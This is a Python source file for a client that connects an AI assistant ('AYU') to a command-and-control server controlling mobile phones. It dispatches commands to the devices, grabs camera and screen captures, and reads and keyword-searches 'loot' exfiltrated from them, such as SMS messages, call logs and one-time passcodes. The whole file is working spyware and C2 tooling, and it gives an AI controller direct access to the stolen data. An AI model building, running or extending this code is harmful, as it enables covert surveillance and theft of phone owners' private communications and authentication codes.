"""
DRONZER Fleet Gateway & Storage Router (dronzer.py).

Acts as the single communication authority between AYU and the DRONZER C2 subsystem:
1. Remote Cloudflare Tunnel: Connects to https://api.dronzer.me (or custom URL) over HTTPS & WSS.
2. Command Dispatching: Sends real-time operational commands to mobile devices via HTTP/WebSocket.
3. Remote Data Vault Access: Queries SQLite command logs, media records, and latest outputs over API.
4. Remote Loot Access: Reads exfiltrated files and searches text across devices over HTTPS.
5. Safety & Circuit Breaking: Intercepts destructive actions and prevents timeouts on offline clients.
"""

from __future__ import annotations

import base64
import hashlib
import json
import logging
import os
import sqlite3
import threading
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import httpx
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

from core.config import (
    DRONZER_API_KEY,
)
from core.config import (
    DRONZER_DB_PATH as DEFAULT_DB_PATH,
)
from core.config import (
    DRONZER_LOOT_DIR as DEFAULT_LOOT_DIR,
)
from core.config import (
    DRONZER_SERVER_URL as DEFAULT_DRONZER_URL,
)

logger = logging.getLogger("AYU.Routers.Dronzer")

DESTRUCTIVE_COMMANDS = {"reset", "confirm_reset"}
AI_DEVICE_ID = os.environ.get("DRONZER_AI_DEVICE_ID", "AYU_AI")
AI_KEY_FILE = Path(__file__).resolve().parents[2] / ".config" / "config" / "dronzer" / "dronzer_ai_key.json"


class AIE2eeCrypto:
    """ECDH (SECP256R1) + AES-256-GCM helper matching Final_DRONZER's E2eeCrypto.kt."""

    PREFIX = "ENCv2:"

    def __init__(self, key_file: Path = AI_KEY_FILE):
        self.key_file = Path(key_file)
        self._private_key: ec.EllipticCurvePrivateKey | None = None
        self.public_key_b64: str = ""
        self._shared_keys: dict[str, bytes] = {}
        self._load_or_create()

    def _load_or_create(self) -> None:
        if self.key_file.exists():
            try:
                data = json.loads(self.key_file.read_text(encoding="utf-8"))
                priv_der = base64.b64decode(data["private_key"])
                loaded = serialization.load_der_private_key(priv_der, password=None)
                if isinstance(loaded, ec.EllipticCurvePrivateKey):
                    self._private_key = loaded
                    self.public_key_b64 = data["public_key"]
                    return
            except Exception:
                pass
        self._private_key = ec.generate_private_key(ec.SECP256R1())
        priv_der = self._private_key.private_bytes(
            serialization.Encoding.DER,
            serialization.PrivateFormat.PKCS8,
            serialization.NoEncryption(),
        )
        pub_der = self._private_key.public_key().public_bytes(
            serialization.Encoding.DER,
            serialization.PublicFormat.SubjectPublicKeyInfo,
        )
        self.public_key_b64 = base64.b64encode(pub_der).decode("ascii")
        self.key_file.parent.mkdir(parents=True, exist_ok=True)
        self.key_file.write_text(
            json.dumps({
                "private_key": base64.b64encode(priv_der).decode("ascii"),
                "public_key": self.public_key_b64,
            }),
            encoding="utf-8",
        )

    def _derive_shared_key(self, peer_pub_b64: str) -> bytes:
        if peer_pub_b64 not in self._shared_keys:
            assert self._private_key is not None
            peer_der = base64.b64decode(peer_pub_b64)
            peer_pub = serialization.load_der_public_key(peer_der)
            if not isinstance(peer_pub, ec.EllipticCurvePublicKey):
                raise ValueError("Invalid EC public key")
            raw_secret = self._private_key.exchange(ec.ECDH(), peer_pub)
            self._shared_keys[peer_pub_b64] = hashlib.sha256(raw_secret).digest()
        return self._shared_keys[peer_pub_b64]

    def decrypt(self, payload: str, peer_pub_b64: str | None) -> str:
        if not isinstance(payload, str) or not payload.startswith(self.PREFIX):
            return payload
        if not peer_pub_b64:
            return "[Encrypted: peer public key unavailable]"
        try:
            iv_b64, ct_b64 = payload[len(self.PREFIX):].split(":", 1)
            iv = base64.b64decode(iv_b64)
            ct = base64.b64decode(ct_b64)
            aes = AESGCM(self._derive_shared_key(peer_pub_b64))
            return aes.decrypt(iv, ct, None).decode("utf-8")
        except Exception:
            return "[Decryption failed: key mismatch]"


class DronzerRouter:
    """Production-grade gateway router for DRONZER client interaction and remote data access."""

    _instance: DronzerRouter | None = None
    _lock = threading.Lock()

    def __init__(
        self,
        base_url: str = DEFAULT_DRONZER_URL,
        api_key: str = DRONZER_API_KEY,
        db_path: Path = DEFAULT_DB_PATH,
        loot_dir: Path = DEFAULT_LOOT_DIR,
    ):
        self.base_url = base_url.rstrip("/")
        self.api_key = api_key or ""
        self.db_path = Path(db_path)
        self.loot_dir = Path(loot_dir)
        self._http_client: httpx.AsyncClient | None = None
        self._e2ee = AIE2eeCrypto()
        self._peer_public_keys: dict[str, str] = {}
        self._ai_registered = False

    @classmethod
    def get_instance(cls) -> DronzerRouter:
        """Thread-safe singleton accessor."""
        with cls._lock:
            if cls._instance is None:
                cls._instance = cls()
            return cls._instance

    async def _get_client(self) -> httpx.AsyncClient:
        """Returns or creates a persistent AsyncClient with Cloudflare Tunnel & API key headers."""
        if self._http_client is None or self._http_client.is_closed:
            headers = {
                "User-Agent": "AYU-AI-DronzerRouter/2.0",
                "Accept": "application/json",
            }
            if self.api_key:
                headers["X-Dronzer-Key"] = self.api_key
                headers["Authorization"] = f"Bearer {self.api_key}"

            self._http_client = httpx.AsyncClient(
                base_url=self.base_url,
                timeout=httpx.Timeout(20.0, connect=8.0),
                headers=headers,
                follow_redirects=True,
            )
        return self._http_client

    async def close(self):
        """Closes active HTTP sessions."""
        if self._http_client and not self._http_client.is_closed:
            await self._http_client.aclose()
            self._http_client = None

    # ── Database Helpers (Local Fallback) ─────────────────────────────────────

    def _get_db_connection(self) -> sqlite3.Connection:
        """Establishes an isolated connection to local dronzer_c2.db if present."""
        if not self.db_path.exists():
            raise FileNotFoundError(f"Local Dronzer database not found at: {self.db_path}")
        conn = sqlite3.connect(str(self.db_path), timeout=10.0, check_same_thread=False)
        conn.row_factory = sqlite3.Row
        conn.execute("PRAGMA journal_mode = WAL;")
        conn.execute("PRAGMA busy_timeout = 5000;")
        return conn

    # ── Safety & Validation ───────────────────────────────────────────────────

    def _validate_safety(self, command: str, confirmed: bool = False) -> None:
        """Guards against unintentional factory resets or destructive wiping."""
        clean_cmd = command.lower().strip().removeprefix("!")
        if clean_cmd in DESTRUCTIVE_COMMANDS and not confirmed:
            raise PermissionError(
                f"Command '!{clean_cmd}' is destructive (Factory Reset). "
                "Explicit operator confirmation is required before execution."
            )

    # ── Fleet & Device Management ─────────────────────────────────────────────

    async def _ensure_ai_registered(self, client: httpx.AsyncClient) -> None:
        if self._ai_registered or not self.api_key:
            return
        try:
            resp = await client.post(
                "/api/devices/register",
                json={
                    "device_id": AI_DEVICE_ID,
                    "public_key": self._e2ee.public_key_b64,
                    "model": "AI Controller",
                },
            )
            if resp.status_code == 200:
                self._ai_registered = True
        except Exception as exc:
            logger.debug("[DronzerRouter] AI virtual device registration skipped: %s", exc)

    async def _get_peer_pub(self, device_id: str) -> str | None:
        if device_id not in self._peer_public_keys:
            await self.get_devices()
        return self._peer_public_keys.get(device_id)

    async def _decrypt_for_device(self, device_id: str | None, value: Any) -> Any:
        if not device_id or not isinstance(value, str) or not value.startswith(AIE2eeCrypto.PREFIX):
            return value
        peer_pub = await self._get_peer_pub(device_id)
        return self._e2ee.decrypt(value, peer_pub)

    async def get_devices(self, online_only: bool = False) -> dict[str, Any]:
        """
        Retrieves active devices from remote Dronzer server via Cloudflare Tunnel.
        Falls back to local SQLite query if server is unreachable and DB is local.
        """
        # 1. Primary: Remote API call over HTTPS
        try:
            client = await self._get_client()
            await self._ensure_ai_registered(client)
            resp = await client.get("/api/devices")
            if resp.status_code == 200:
                data = resp.json()
                for d in data.get("devices", []):
                    if d.get("device_id") and d.get("public_key"):
                        self._peer_public_keys[d["device_id"]] = d["public_key"]
                if online_only:
                    active_ids = set(data.get("active_ids", []))
                    data["devices"] = [
                        d for d in data.get("devices", []) if d.get("device_id") in active_ids
                    ]
                    data["total_registered"] = len(data["devices"])
                return {"success": True, "source": f"remote_api ({self.base_url})", **data}
        except Exception as exc:
            logger.debug("[DronzerRouter] Remote get_devices on %s failed: %s", self.base_url, exc)

        # 2. Secondary fallback: Local SQLite direct read (if running locally)
        if self.db_path.exists():
            try:
                conn = self._get_db_connection()
                cursor = conn.cursor()
                if online_only:
                    cursor.execute("SELECT * FROM devices WHERE status = 'online' ORDER BY last_seen DESC")
                else:
                    cursor.execute("SELECT * FROM devices ORDER BY last_seen DESC")
                rows = [dict(r) for r in cursor.fetchall()]
                conn.close()
                return {
                    "success": True,
                    "source": "local_sqlite_vault",
                    "connected_count": sum(1 for r in rows if r.get("status") == "online"),
                    "total_registered": len(rows),
                    "active_ids": [r["device_id"] for r in rows if r.get("status") == "online"],
                    "devices": rows,
                }
            except Exception as db_exc:
                logger.debug("[DronzerRouter] Local SQLite read error: %s", db_exc)

        return {
            "success": False,
            "source": "error",
            "error": f"Failed to connect to Dronzer server at {self.base_url}.",
            "devices": [],
        }

    # ── Command Execution ─────────────────────────────────────────────────────

    async def execute_command(
        self,
        command: str,
        arg: str | None = None,
        device_id: str | None = None,
        timeout: float = 15.0,
        confirmed: bool = False,
    ) -> dict[str, Any]:
        """
        Executes an operational command on a live device via Cloudflare Tunnel.
        Parses output and decodes base64 visual media (c1, c2, ss) for instant AI perception.
        """
        clean_cmd = command.lower().strip().removeprefix("!")
        self._validate_safety(clean_cmd, confirmed=confirmed)

        payload: dict[str, Any] = {
            "command": clean_cmd,
            "arg": arg,
            "device_id": device_id,
            "timeout": float(timeout),
        }

        try:
            client = await self._get_client()
            resp = await client.post("/api/commands/execute", json=payload, timeout=timeout + 5.0)

            if resp.status_code == 200:
                result = resp.json()

                # Handle broadcast (device_id="all") responses cleanly
                if "receipts" in result and "output" not in result:
                    receipts = result.get("receipts", [])
                    decrypted_receipts = []
                    for r in receipts:
                        r_dev = r.get("device_id")
                        r_text = await self._decrypt_for_device(r_dev, r.get("output_text"))
                        decrypted_receipts.append(
                            {
                                "device_id": r_dev,
                                "success": r.get("success"),
                                "output_text": r_text,
                                "media_path": r.get("media_path"),
                            }
                        )
                    return {
                        "success": True,
                        "command": clean_cmd,
                        "device_id": "all",
                        "total_targeted": result.get("total_targeted", len(receipts)),
                        "successful_count": result.get("successful_count", len(receipts)),
                        "message": result.get("message"),
                        "receipts": decrypted_receipts,
                    }

                effective_dev = result.get("device_id") or device_id
                raw_out = await self._decrypt_for_device(effective_dev, result.get("output"))
                receipt = result.get("receipt") or {}
                if isinstance(receipt, dict) and "output_text" in receipt:
                    receipt["output_text"] = await self._decrypt_for_device(effective_dev, receipt.get("output_text"))
                media_path = result.get("media_path") or receipt.get("media_path")

                # Detect and decode image frames for multimodal AI consumption
                image_bytes = None
                mime_type = "image/jpeg"
                output_type = "text"

                if clean_cmd in ("c1", "c2", "ss", "getimg") or (
                    isinstance(raw_out, str) and raw_out.startswith("data:image/")
                ):
                    output_type = "image"
                    b64_str = raw_out
                    if isinstance(b64_str, str):
                        if b64_str.startswith("data:image/png"):
                            mime_type = "image/png"
                        if "," in b64_str:
                            b64_str = b64_str.split(",", 1)[1]
                        try:
                            image_bytes = base64.b64decode(b64_str)
                            if image_bytes.startswith(b"\x89PNG"):
                                mime_type = "image/png"
                        except Exception:
                            image_bytes = None

                out_text = await self._decrypt_for_device(
                    effective_dev,
                    result.get("output_text") or receipt.get("output_text"),
                )
                return {
                    "success": True,
                    "command": clean_cmd,
                    "device_id": effective_dev,
                    "output_type": output_type,
                    "mime_type": mime_type,
                    "output": raw_out if output_type != "image" else "[Base64 Image Data Captured]",
                    "output_text": out_text or str(raw_out),
                    "media_path": media_path,
                    "image_bytes": image_bytes,
                    "receipt": receipt,
                }

            error_detail = resp.text
            try:
                error_detail = resp.json().get("detail", error_detail)
            except Exception:
                pass

            return {
                "success": False,
                "command": clean_cmd,
                "device_id": device_id,
                "http_status": resp.status_code,
                "error": error_detail,
            }

        except httpx.ConnectError:
            return {
                "success": False,
                "command": clean_cmd,
                "device_id": device_id,
                "error": f"Cannot reach Dronzer server at {self.base_url}. Verify Cloudflare Tunnel.",
            }
        except httpx.TimeoutException:
            return {
                "success": False,
                "command": clean_cmd,
                "device_id": device_id,
                "error": f"Execution timed out after {timeout} seconds on remote server.",
            }
        except Exception as exc:
            return {
                "success": False,
                "command": clean_cmd,
                "device_id": device_id,
                "error": f"Unexpected execution error: {exc}",
            }

    # ── Remote Vault & History Queries ────────────────────────────────────────

    async def get_device_logs(self, device_id: str, limit: int = 50) -> list[dict[str, Any]]:
        """Retrieves command logs from remote server API (with local SQLite fallback)."""
        try:
            client = await self._get_client()
            resp = await client.get(f"/api/devices/{device_id}/logs", params={"limit": limit})
            if resp.status_code == 200:
                logs = resp.json().get("logs", [])
                peer_pub = await self._get_peer_pub(device_id)
                for item in logs:
                    if isinstance(item.get("output_text"), str):
                        item["output_text"] = self._e2ee.decrypt(item["output_text"], peer_pub)
                return logs
        except Exception as exc:
            logger.debug("[DronzerRouter] Remote get_device_logs failed (%s), checking local SQLite.", exc)

        if self.db_path.exists():
            try:
                conn = self._get_db_connection()
                cursor = conn.cursor()
                cursor.execute(
                    """
                    SELECT id, dispatch_id, device_id, command, category, status,
                           output_type, output_text, media_path, file_name, file_size_bytes, timestamp
                    FROM command_logs
                    WHERE device_id = ?
                    ORDER BY id DESC LIMIT ?
                    """,
                    (device_id, limit),
                )
                rows = [dict(r) for r in cursor.fetchall()]
                conn.close()
                return rows
            except Exception:
                pass
        return []

    async def get_device_latest_outputs(self, device_id: str) -> dict[str, Any]:
        """Retrieves latest command outputs from remote server API (with local SQLite fallback)."""
        try:
            client = await self._get_client()
            resp = await client.get(f"/api/devices/{device_id}/output/latest")
            if resp.status_code == 200:
                latest = resp.json().get("latest_outputs", {})
                peer_pub = await self._get_peer_pub(device_id)
                for item in latest.values():
                    if isinstance(item, dict) and isinstance(item.get("output_text"), str):
                        item["output_text"] = self._e2ee.decrypt(item["output_text"], peer_pub)
                return latest
        except Exception as exc:
            logger.debug("[DronzerRouter] Remote get_device_latest_outputs failed (%s), checking local SQLite.", exc)

        if self.db_path.exists():
            try:
                conn = self._get_db_connection()
                cursor = conn.cursor()
                cursor.execute(
                    """
                    SELECT * FROM command_logs
                    WHERE id IN (
                        SELECT MAX(id) FROM command_logs WHERE device_id = ? GROUP BY command
                    )
                    ORDER BY timestamp DESC
                    """,
                    (device_id,),
                )
                rows = [dict(r) for r in cursor.fetchall()]
                conn.close()
                return {r["command"]: r for r in rows}
            except Exception:
                pass
        return {}

    async def get_media_uploads(self, device_id: str, limit: int = 50) -> list[dict[str, Any]]:
        """Retrieves media records from remote server API (with local SQLite fallback)."""
        try:
            client = await self._get_client()
            resp = await client.get(f"/api/devices/{device_id}/media", params={"limit": limit})
            if resp.status_code == 200:
                return resp.json().get("media", [])
        except Exception as exc:
            logger.debug("[DronzerRouter] Remote get_media_uploads failed (%s), checking local SQLite.", exc)

        if self.db_path.exists():
            try:
                conn = self._get_db_connection()
                cursor = conn.cursor()
                cursor.execute(
                    """
                    SELECT id, device_id, command, media_type, file_name, file_path, file_size_bytes, timestamp
                    FROM media_uploads
                    WHERE device_id = ?
                    ORDER BY id DESC LIMIT ?
                    """,
                    (device_id, limit),
                )
                rows = [dict(r) for r in cursor.fetchall()]
                conn.close()
                return rows
            except Exception:
                pass
        return []

    # ── Remote Loot Queries (Over HTTPS) ──────────────────────────────────────

    async def get_device_loot_inventory(self, device_id: str) -> dict[str, Any]:
        """Retrieves loot file inventory from remote server API (with local folder fallback)."""
        try:
            client = await self._get_client()
            resp = await client.get(f"/api/devices/{device_id}/loot")
            if resp.status_code == 200:
                return resp.json()
        except Exception as exc:
            logger.debug("[DronzerRouter] Remote get_device_loot_inventory failed (%s), checking local folder.", exc)

        dev_dir = self.loot_dir / device_id
        if not dev_dir.exists():
            return {"device_id": device_id, "exists": False, "files": [], "categories": {}}

        categories: dict[str, list[dict[str, Any]]] = {}
        all_files: list[dict[str, Any]] = []

        for p in dev_dir.rglob("*"):
            if p.is_file():
                rel_path = p.relative_to(dev_dir).as_posix()
                top_folder = rel_path.split("/")[0] if "/" in rel_path else "root"
                file_info = {
                    "path": rel_path,
                    "category": top_folder,
                    "size_bytes": p.stat().st_size,
                    "is_archive": "archive/" in rel_path,
                    "modified": datetime.fromtimestamp(p.stat().st_mtime, tz=UTC).isoformat(),
                }
                all_files.append(file_info)
                categories.setdefault(top_folder, []).append(file_info)

        return {
            "device_id": device_id,
            "exists": True,
            "total_files": len(all_files),
            "categories": categories,
            "files": all_files,
        }

    async def get_commands(self) -> dict[str, Any]:
        """Dynamically fetches the live command catalog from the remote DRONZER server."""
        try:
            client = await self._get_client()
            resp = await client.get("/api/commands")
            if resp.status_code == 200:
                return {"success": True, **resp.json()}
        except Exception as exc:
            logger.debug("[DronzerRouter] Remote get_commands failed: %s", exc)
        return {"success": False, "error": f"Could not fetch command registry from {self.base_url}."}

    async def read_loot_file(
        self, device_id: str, relative_file_path: str, max_chars: int = 20000
    ) -> dict[str, Any]:
        """
        Reads a specific text loot file (e.g. 'messages/sms.txt', 'calls/calllogs.txt').
        Normalizes prefixes like 'loot/{device_id}/' automatically and fetches via HTTPS.
        """
        clean_rel = relative_file_path.replace("\\", "/").lstrip("/")
        prefix = f"loot/{device_id}/"
        if clean_rel.startswith(prefix):
            clean_rel = clean_rel[len(prefix):]
        elif clean_rel.startswith("loot/"):
            parts = clean_rel.split("/", 2)
            if len(parts) == 3:
                clean_rel = parts[2]

        # 1. Fetch from remote Cloudflare server
        try:
            client = await self._get_client()
            resp = await client.get(f"/loot/{device_id}/{clean_rel}")
            if resp.status_code == 200:
                peer_pub = await self._get_peer_pub(device_id)
                content = self._e2ee.decrypt(resp.text, peer_pub)
                return {
                    "success": True,
                    "device_id": device_id,
                    "file_path": clean_rel,
                    "total_chars": len(content),
                    "truncated": len(content) > max_chars,
                    "content": content[:max_chars],
                }
        except Exception as exc:
            logger.debug("[DronzerRouter] Remote read_loot_file failed (%s), checking local disk.", exc)

        # 2. Local fallback
        target_path = (self.loot_dir / device_id / clean_rel).resolve()
        if target_path.exists():
            try:
                content = target_path.read_text(encoding="utf-8", errors="replace")
                return {
                    "success": True,
                    "device_id": device_id,
                    "file_path": clean_rel,
                    "total_chars": len(content),
                    "truncated": len(content) > max_chars,
                    "content": content[:max_chars],
                }
            except Exception as e:
                return {"success": False, "error": f"Error reading local loot: {e}"}

        return {"success": False, "error": f"Loot file not found: {clean_rel}"}

    async def search_loot(
        self,
        query: str,
        device_id: str | None = None,
        category: str | None = None,
        max_matches: int = 25,
    ) -> list[dict[str, Any]]:
        """
        Searches text loot files for keywords (OTPs, contacts, messages).
        Tries remote server /api/loot/search first, then falls back to inventory search stream.
        """
        clean_query = query.lower()

        # 1. Primary: Remote server search endpoint
        try:
            client = await self._get_client()
            resp = await client.post(
                "/api/loot/search",
                json={
                    "query": query,
                    "device_id": device_id,
                    "category": category,
                    "max_matches": max_matches,
                },
            )
            if resp.status_code == 200:
                return resp.json().get("matches", [])
        except Exception:
            pass

        # 2. Stream fallback: Fetch inventory and grep text files over HTTPS across ALL registered devices
        matches: list[dict[str, Any]] = []
        try:
            if device_id:
                dev_list = [device_id]
            else:
                devs_data = await self.get_devices(online_only=False)
                dev_list = [d["device_id"] for d in devs_data.get("devices", []) if d.get("device_id")]
                if not dev_list:
                    dev_list = devs_data.get("active_ids", [])
            for did in dev_list:
                inv = await self.get_device_loot_inventory(did)
                for f in inv.get("files", []):
                    fpath = f.get("path", "")
                    if category and not fpath.startswith(category):
                        continue
                    if not fpath.endswith(".txt") or f.get("is_archive"):
                        continue
                    res = await self.read_loot_file(did, fpath)
                    if res.get("success"):
                        for line_no, line in enumerate(res.get("content", "").splitlines(), start=1):
                            if clean_query in line.lower():
                                matches.append({
                                    "device_id": did,
                                    "file": fpath,
                                    "line_number": line_no,
                                    "match": line.strip()[:200],
                                })
                                if len(matches) >= max_matches:
                                    return matches
        except Exception as exc:
            logger.debug("[DronzerRouter] Search stream fallback notice: %s", exc)

        return matches


# Global router accessor
def get_dronzer_router() -> DronzerRouter:
    """Returns the singleton DronzerRouter instance."""
    return DronzerRouter.get_instance()
